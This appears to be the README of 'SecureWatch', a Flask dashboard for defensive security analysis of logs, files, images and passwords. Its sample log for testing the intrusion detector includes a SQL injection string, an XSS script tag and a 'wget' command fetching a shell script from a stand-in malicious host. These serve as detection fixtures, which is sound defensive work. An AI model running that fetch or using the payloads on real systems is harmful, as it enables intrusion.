SecureWatch — AI Security Dashboard
A professional Flask-based cybersecurity dashboard with 7 modules. No networking required — all analysis is file-based.

🚀 Quick Setup
# 1. Install dependencies
pip install flask pillow

# 2. Run the app
python app.py

# 3. Open browser
http://localhost:6969

🛡️ Modules
Module	What It Does	Security Concept
Log Intrusion AI	Detects brute force, SQLi, XSS, path traversal, privilege escalation in log files	SIEM / IDS
File Integrity Monitor	SHA-256 baseline + detect size/hash/permission changes	Tripwire-style integrity
File Anomaly Scanner	Double extensions, magic bytes vs extension mismatch, entropy, suspicious strings	Malware prevention
Steganography Detector	LSB distribution, pixel entropy, trailing data after EOF	Data hiding detection
Password Analyzer	Entropy scoring, common password check, reuse detection	Authentication hardening
Log Integrity Verifier	Seals logs with SHA-256 + per-line hashes; detects post-incident tampering	Anti-forensics detection
🧪 Test Files
Log Intrusion AI — Create a file test.log with:

Failed password for root from 192.168.1.100 port 22
Failed password for admin from 192.168.1.100 port 22
Failed password for user from 192.168.1.100 port 22
SELECT * FROM users WHERE id=1 OR 1=1--
<script>alert('xss')</script>
wget http://malicious.com/shell.sh
File Anomaly — Try uploading photo.jpg.exe or any .bat file.

Password Analyzer — Paste passwords like: password, admin, 123456, P@ssw0rd!2024#SecureX

📋 Dependencies
Flask — Web framework
Pillow — Image analysis for steganography detection (optional; basic analysis works without it)
No database. No network sockets. Pure file-based analysis.
